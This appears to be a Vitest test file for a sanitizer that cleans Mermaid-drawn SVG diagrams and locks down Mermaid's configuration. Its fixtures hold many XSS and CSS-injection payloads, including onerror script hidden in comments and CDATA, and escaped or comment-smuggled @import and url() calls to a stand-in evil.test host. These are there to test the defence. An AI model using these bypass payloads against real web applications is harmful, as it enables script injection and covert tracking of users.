/// <reference types="node" />
import nodeConsole from "node:console";
import { afterEach, describe, expect, it, vi } from "vitest";
import { MERMAID, mermaidConfig } from "../src/diagram/mermaid.ts";
import { cleanSvg, cleanSvgElement, inertCss, mountSvg, nodeIdOf } from "../src/review/diagram.tsx";

afterEach(() => document.body.replaceChildren());

/** An SVG drawn from `markup`, in SVG's namespace as Mermaid draws. */
const svgOf = (markup: string) => `<svg xmlns="http://www.w3.org/2000/svg">${markup}</svg>`;

/** A diagram's SVG cleaned and mounted, as `Diagram` mounts it, in a host on the page. */
const mounted = (svg: string): HTMLElement => {
	const host = document.createElement("div");
	document.body.append(host);
	const clean = cleanSvgElement(svg);

	if (clean === null) {
		throw new Error(`Nothing to mount from ${svg}`);
	}

	mountSvg(host, clean);

	return host;
};

/** The first group in an SVG drawn from `markup`, as a diagram's node is. */
const svgGroup = (markup: string): Element => {
	const svg = new DOMParser().parseFromString(
		`<svg xmlns="http://www.w3.org/2000/svg">${markup}</svg>`,
		"image/svg+xml",
	);

	const group = svg.querySelector("g");

	if (group === null) {
		throw new Error(`No group in ${markup}`);
	}

	return group;
};

describe("a diagram's nodes", () => {
	it("reads a mermaid 12 node's id after the diagram's own, hyphens and all", () =>
		expect(
			nodeIdOf(svgGroup('<g id="loopback-diagram-1-flowchart-api-gateway-0" class="node"/>')),
		).toBe("api-gateway"));

	it("reads a mermaid node's id from its group", () =>
		expect(nodeIdOf(svgGroup('<g id="flowchart-Stripe-3" class="node"/>'))).toBe("Stripe"));
});

describe("a drawn diagram", () => {
	it("keeps scripts, handlers and links out of a drawn diagram", () => {
		const out = cleanSvg(
			'<svg onload="x()"><script>x()</script><a href="https://evil"><text>t</text></a><foreignObject><div/></foreignObject><use href="#n1"/></svg>',
		);

		expect(out).not.toMatch(/script|onload|evil|foreignObject/);
		expect(out).toContain("<text>t</text>");
		expect(out).toContain('href="#n1"');
	});

	it.each([
		[
			"a box's name",
			'<foreignObject><div xmlns="http://www.w3.org/1999/xhtml">Pay</div></foreignObject>',
		],
		["a choice's", "<switch><foreignObject><p>Pay</p></foreignObject><text>Pay</text></switch>"],
		["a link's, in HTML", '<a href="#x"><foreignObject><p>Pay</p></foreignObject></a>'],
		["HTML by itself", '<p xmlns="http://www.w3.org/1999/xhtml">Pay</p>'],
	])("draws nothing at all where %s would go with what it takes out", (_what, markup) =>
		expect(
			cleanSvgElement(
				`<svg xmlns="http://www.w3.org/2000/svg"><g><rect/>${markup}</g><text>t</text></svg>`,
			),
		).toBeNull(),
	);

	it("keeps a drawing whose code and empty HTML it takes out", () =>
		expect(
			cleanSvgElement(
				'<svg xmlns="http://www.w3.org/2000/svg"><script>x()</script><foreignObject> <div/> </foreignObject><text>t</text></svg>',
			)?.textContent,
		).toBe("t"));

	it("drops xml:base, which points a link beside it somewhere else", () => {
		const out = cleanSvg(
			'<svg xmlns="http://www.w3.org/2000/svg"><image id="i" href="#frag" xml:base="https://e.example/"/></svg>',
		);

		expect(out).not.toMatch(/xml:base|e\.example/);
		expect(out).toContain('href="#frag"');
	});

	it("keeps out HTML that would leave the drawing and act on the page", () => {
		const out = cleanSvg(
			'<svg xmlns="http://www.w3.org/2000/svg"><g><text>t</text></g><meta xmlns="http://www.w3.org/1999/xhtml" http-equiv="refresh" content="0;url=https://evil"/><img src="x"/><set attributeName="href" to="https://evil"/></svg>',
		);

		expect(out).not.toMatch(/meta|refresh|evil|img|set/);
		expect(out).toContain("<text>t</text>");
	});
});

/** Markup an XML parser reads as inert, which the HTML parser would read as a live <img>. */
const HIDDEN = {
	comment: svgOf("<g><!--><img src=x onerror=alert(1)>--></g>"),
	"processing instruction": svgOf("<?x ><img src=x onerror=alert(1)>?>"),
	"CDATA section in a title": svgOf(
		"<title><![CDATA[</title><img src=x onerror=alert(1)>]]></title>",
	),
	"CDATA section in a style": svgOf(
		"<title><style><![CDATA[</style><img src=x onerror=alert(1)>]]></style></title>",
	),
} as const;

describe("a drawn diagram on the page", () => {
	it.each(Object.entries(HIDDEN))(
		"keeps markup hidden in a %s from reaching the page",
		(_kind, svg) => {
			// What a payload leaves in a <style> is its markup as text, which jsdom says it can't read
			// as CSS, as a browser would ignore it. That note is all it may say. jsdom says it on Node's
			// own console, which it holds from before the test's.
			const notes = vi.spyOn(nodeConsole, "error").mockImplementation(() => {});
			const html = document.createElement("div");
			document.body.append(html);
			html.innerHTML = cleanSvg(svg);
			expect(html.querySelector("img, [onerror]")).toBeNull();
			const host = mounted(svg);
			expect(host.shadowRoot?.querySelector("img, [onerror]")).toBeNull();
			expect(document.querySelector("img, [onerror]")).toBeNull();

			for (const [note] of notes.mock.calls) {
				expect(String(note)).toMatch(/Could not parse CSS/);
			}

			notes.mockRestore();
		},
	);

	it("keeps an outside URL out of a drawn diagram's styles and paint, and its own references in", () => {
		const out = cleanSvg(
			svgOf(
				[
					"<style>",
					"@import url(https://evil.test/a.css);",
					'@import "https://evil.test/b.css";',
					"@font-face { font-family: x; src: url(https://evil.test/f.woff) }",
					'.n { fill: url("https://evil.test/p.png"); background: image-set("https://evil.test/i.png" 1x) }',
					".m { marker-end: url(#arrow) }",
					"</style>",
					'<rect style="fill: url(https://evil.test/s.png)" fill="url(https://evil.test/f.png)" filter="url(#shadow)"/>',
				].join(""),
			),
		);

		expect(out).not.toMatch(/evil|@import|@font-face|image-set/);
		expect(out).toContain("url(#arrow)");
		expect(out).toContain('filter="url(#shadow)"');
	});

	it("keeps a diagram's styles inside it, where no rule can reach the page", () => {
		const host = mounted(
			svgOf("<style>body { display: none } text { fill: red }</style><text>t</text>"),
		);

		expect(host.shadowRoot?.querySelector("svg style")?.textContent).toContain(
			"body { display: none }",
		);
		expect(host.shadowRoot?.querySelector("text")?.textContent).toBe("t");
		// Not in the page's own tree, where a rule would reach the page. (jsdom applies a shadow root's
		// styles page-wide and lists them in document.styleSheets; Chrome keeps them in the shadow root.)
		expect(document.querySelectorAll("style")).toHaveLength(0);
		expect(host.children).toHaveLength(0);
	});
});

describe("a Mermaid source", () => {
	it("has a journey's names set as text, which the drawing keeps, whatever it asks for", async () => {
		const { default: mermaid } = await import("mermaid");
		mermaid.initialize(mermaidConfig(mermaid.mermaidAPI.defaultConfig));
		await mermaid.parse(
			[
				'%%{init: {"journey": {"textPlacement": "fo"}}}%%',
				"journey",
				"  section Card",
				"    Enter card: 4: Customer",
			].join("\n"),
		);

		expect(mermaid.mermaidAPI.getConfig().journey).toMatchObject({
			textPlacement: "tspan",
			useMaxWidth: false,
		});
	});

	it("lets no %%{init}%% change the theme's CSS, any font or font size, colours or labels", async () => {
		const { default: mermaid } = await import("mermaid");
		mermaid.initialize(mermaidConfig(mermaid.mermaidAPI.defaultConfig));
		await mermaid.parse(
			[
				'%%{init: {"themeCSS": "body { display: none }", "fontSize": 9, "fontFamily": "x",',
				' "themeVariables": {"fontSize": "9px", "primaryColor": "#f6821f"}, "htmlLabels": true,',
				' "flowchart": {"htmlLabels": true, "useMaxWidth": true},',
				' "sequence": {"messageFontSize": 9, "actorFontSize": 9, "noteFontSize": 9,',
				' "messageFontFamily": "Comic Sans MS"}, "c4": {"personFontSize": 9}}}%%',
				"flowchart LR",
				"  A --> B",
			].join("\n"),
		);
		const config = mermaid.mermaidAPI.getConfig();
		expect(config.themeCSS ?? "").not.toContain("display");
		expect(config.fontSize).not.toBe(9);
		expect(config.fontFamily).toBe(MERMAID.fontFamily);
		expect(config.themeVariables.fontSize).toBe("15px");
		expect(config.themeVariables.primaryColor).toBe("#1c1d22");
		expect(config.htmlLabels).toBe(false);
		expect(config.flowchart?.htmlLabels).toBe(false);
		expect(config.flowchart?.useMaxWidth).toBe(false);
		expect(config.sequence?.messageFontSize).not.toBe(9);
		expect(config.sequence?.actorFontSize).not.toBe(9);
		expect(config.sequence?.noteFontSize).not.toBe(9);
		expect(config.sequence?.messageFontFamily).not.toBe("Comic Sans MS");
		expect(config.c4?.personFontSize).not.toBe(9);
	});

	it("lays every diagram type out at its natural size, a gantt chart at Mermaid's own width, never the page's", async () => {
		const { default: mermaid } = await import("mermaid");
		mermaid.initialize(mermaidConfig(mermaid.mermaidAPI.defaultConfig));
		await mermaid.parse(
			[
				'%%{init: {"gantt": {"useMaxWidth": true}, "timeline": {"useMaxWidth": true}}}%%',
				"gantt",
				"  section Build",
				"    Schema :a1, 2024-01-01, 7d",
			].join("\n"),
		);

		// The config's sections, by name, as far as this reads them.
		const config = new Map<
			string,
			{ useMaxWidth?: boolean; useWidth?: number; flowchart?: { useMaxWidth?: boolean } }
		>(Object.entries(mermaid.mermaidAPI.getConfig()));

		// Every section a diagram type reads `useMaxWidth` from in Mermaid 12.3: class and requirement
		// diagrams read `state`'s, kanban `mindmap`'s, and the railroad diagrams `railroad`'s.
		const sections = [
			"flowchart",
			"swimlane",
			"agentflow",
			"sequence",
			"gantt",
			"journey",
			"state",
			"er",
			"pie",
			"quadrantChart",
			"xyChart",
			"requirement",
			"mindmap",
			"ishikawa",
			"kanban",
			"timeline",
			"gitGraph",
			"c4",
			"sankey",
			"block",
			"packet",
			"treeView",
			"architecture",
			"eventmodeling",
			"radar",
			"usecase",
			"venn",
			"cynefin",
			"treemap",
			"railroad",
			"wardley-beta",
		];

		expect(
			sections.filter((section) => config.get(section)?.useMaxWidth !== false),
			"shrunk to fit",
		).toEqual([]);
		expect(config.get("c4")?.flowchart?.useMaxWidth).toBe(false);
		expect(config.get("gantt")?.useWidth).toBe(1200);
	});

	it.each([
		[
			"directive",
			'%%{init: {"quadrantChart": {"xAxisLabelFontSize": 9, "yAxisLabelFontSize": 9, "pointLabelFontSize": 9}}}%%',
		],
		[
			"front matter",
			[
				"---",
				"config:",
				"  quadrantChart:",
				"    xAxisLabelFontSize: 9",
				"    yAxisLabelFontSize: 9",
				"    pointLabelFontSize: 9",
				"---",
			].join("\n"),
		],
	])(
		"lets no %s shrink a quadrant chart's labels, as Mermaid names every font and size",
		async (_way, setting) => {
			const { default: mermaid } = await import("mermaid");
			mermaid.initialize(mermaidConfig(mermaid.mermaidAPI.defaultConfig));
			await mermaid.parse(
				[
					setting,
					"quadrantChart",
					"  x-axis Low --> High",
					"  y-axis Low --> High",
					"  A: [0.3, 0.6]",
				].join("\n"),
			);
			const quadrant = mermaid.mermaidAPI.getConfig().quadrantChart;
			expect(quadrant?.xAxisLabelFontSize).not.toBe(9);
			expect(quadrant?.yAxisLabelFontSize).not.toBe(9);
			expect(quadrant?.pointLabelFontSize).not.toBe(9);
		},
	);
});

/**
 * CSS that would fetch from elsewhere, each hidden a way the CSS parser undoes: escapes it decodes,
 * and a removal that would join what is left into a new `url(` or `@import`.
 */
const HIDDEN_FETCHES = {
	"an escaped @import": String.raw`<style>@\69mport "https://evil.test/a.css";</style>`,
	"an @import split by another": '<style>@imp@import;ort "https://evil.test/b.css";</style>',
	"an escaped url( in a style element": String.raw`<style>svg { background: u\72l(https://evil.test/c.png) }</style>`,
	"an escaped url( in a style attribute": String.raw`<rect style="mask-image: u\72l(https://evil.test/d.png)"/>`,
	"an escaped url( in a paint attribute": String.raw`<rect fill="u\72l(https://evil.test/e.svg#p)"/>`,
	"a url( escaped from its first letter": String.raw`<style>svg { background: \75rl(https://evil.test/f.png) }</style>`,
	"a url( split by an @import":
		"<style>.a { fill: u@import;rl(https://evil.test/g.svg#p) }</style>",
	"a url( split by a @font-face":
		"<style>.a { fill: u@font-face{}rl(https://evil.test/h.svg#p) }</style>",
	"an image-set": '<style>svg { background: image-set("https://evil.test/i.png" 1x) }</style>',
	"an escaped image-set": String.raw`<style>svg { background: \69mage-set("https://evil.test/j.png" 1x) }</style>`,
} as const;

/**
 * The re-review's payloads: CSS the old cleaning read differently from Chrome, where a comment hid in
 * a `url(#…)`, a string, a CR or an escaped line break, and what followed fetched or moved the host.
 */
const UNREADABLE = {
	"a comment opened in a url(#…)":
		"<style>.a{fill:url(#/*)}svg{background:url(https://evil.test/1.png)}.b{x:1/**/}</style>",
	"the same in a style attribute":
		'<rect style="fill:url(#/*);mask-image:url(https://evil.test/2.png);x:/**/"/>',
	"an image-set behind one":
		'<style>.a{fill:url(#/*)}svg{background:image-set("https://evil.test/3.png" 1x)}.b{x:1/**/}</style>',
	"an @import behind one": '<style>@x url(#/*);@import "https://evil.test/4.css";@y{/**/}</style>',
	"an attribute selector behind one":
		'<style>.a{fill:url(#/*)}rect[width^="1"]{mask-image:url(https://evil.test/5.png)}.b{x:1/**/}</style>',
	"the page's mode read through :host-context":
		'<style>.a{fill:url(#/*)}:host-context(html[data-mode="dark"]) svg{background:url(https://evil.test/6.png)}.b{x:1/**/}</style>',
	"a quote the browser reads as a bad URL":
		'<style>.a{fill:url(#")}.b{x:"/*"}svg{background:url(https://evil.test/7.png)}.c{x:"*/"}</style>',
	"a CR that ends a string":
		'<style>.a{x:"&#13;"/*"}svg{background:url(https://evil.test/8.png)}.b{x:"*/"}</style>',
	"an escaped CR LF that continues one":
		'<style>.a{x:"\\&#13;\n/*"}svg{background:url(https://evil.test/9.png)}.b{x:"*/"}</style>',
	"a fixed host behind a comment":
		"<style>.a{fill:url(#/*)}:host{position:fixed!important;inset:0!important}.b{x:1/**/}</style>",
	"a host named through a comment":
		"<style>:/**/host{position:fixed!important;inset:0!important}:/**/HOST{inset:0}:/**/host-context(body){inset:0}</style>",
	"a same-origin path behind a fragment":
		"<style>svg{background:url(/*/../evil-probe?q=*/#x)}</style>",
} as const;

/**
 * A `url()` whose fragment comes after a character JavaScript calls whitespace and CSS doesn't: the
 * browser reads a path, and fetches it from the inbox's own origin.
 */
const NOT_OWN = {
	"a no-break space": "<style>svg{background:url(&#xA0;#x)}</style>",
	"a quoted no-break space": '<style>svg{background:url("&#xA0;#x")}</style>',
	"a line separator": "<style>svg{background:url(&#x2028;#x)}</style>",
	"ideographic spaces in a style attribute": '<rect style="mask-image:url(&#x3000;&#x3000;#x)"/>',
	"a byte order mark": "<style>svg{background:url('&#xFEFF;#x')}</style>",
} as const;

/** CSS functions that fetch, which Chrome doesn't support yet. */
const LATENT = {
	"src()": '<style>svg{background:src("https://evil.test/a.png")}</style>',
	"image()": '<style>svg{background:image("https://evil.test/b.png")}</style>',
	"cross-fade()":
		'<style>svg{background:cross-fade("https://evil.test/c.png", "https://evil.test/d.png")}</style>',
} as const;

describe("a drawn diagram's CSS", () => {
	// What is left is what the CSS parser reads: nothing that fetches, and no escape that could
	// decode into it. (A piece like `@imp ort "https://…"` may stay, as inert as any unknown rule.)
	it.each(Object.entries(HIDDEN_FETCHES))("keeps out %s", (_kind, markup) =>
		expect(cleanSvg(svgOf(markup))).not.toMatch(/url\(|@import|@font-face|image-set\(|\\/i),
	);

	it("leaves CSS that fetches nothing and hides nothing exactly as written", () => {
		const css =
			'.label { font-family: "system-ui"; } .m { marker-end: url(#arrow) } .n { fill: url("#g") }';

		expect(inertCss(css)).toBe(css);
	});

	it.each(Object.entries(UNREADABLE))(
		"refuses CSS it can't read as the browser does: %s",
		(_kind, markup) => {
			const out = cleanSvg(svgOf(markup));
			expect(out).not.toMatch(/evil|:host|@import|image-set|cross-fade|\/\*|\\/i);
		},
	);

	it.each(Object.entries(NOT_OWN))(
		"takes out a url( that only looks like a part of the drawing: %s",
		(_kind, markup) => expect(cleanSvg(svgOf(markup))).not.toMatch(/url\(/),
	);

	it.each(Object.entries(LATENT))(
		"keeps out %s, which Chrome will fetch once it ships it",
		(_kind, markup) => expect(cleanSvg(svgOf(markup))).not.toMatch(/evil/),
	);

	it("keeps a diagram's rules off the element it is drawn in", () => {
		const out = cleanSvg(
			svgOf(
				String.raw`<style>:host { position: fixed; inset: 0 } :host-context(body) svg { opacity: 0 } :\68 ost { z-index: 9 }</style>`,
			),
		);

		expect(out).not.toMatch(/host|\\68/i);
	});

	it("holds what the diagram draws to its own box", () => {
		const host = mounted(svgOf("<text>t</text>"));
		expect(host.shadowRoot?.querySelector("style")?.textContent).toMatch(
			/:host \{[^}]*contain: paint !important/,
		);
	});
});
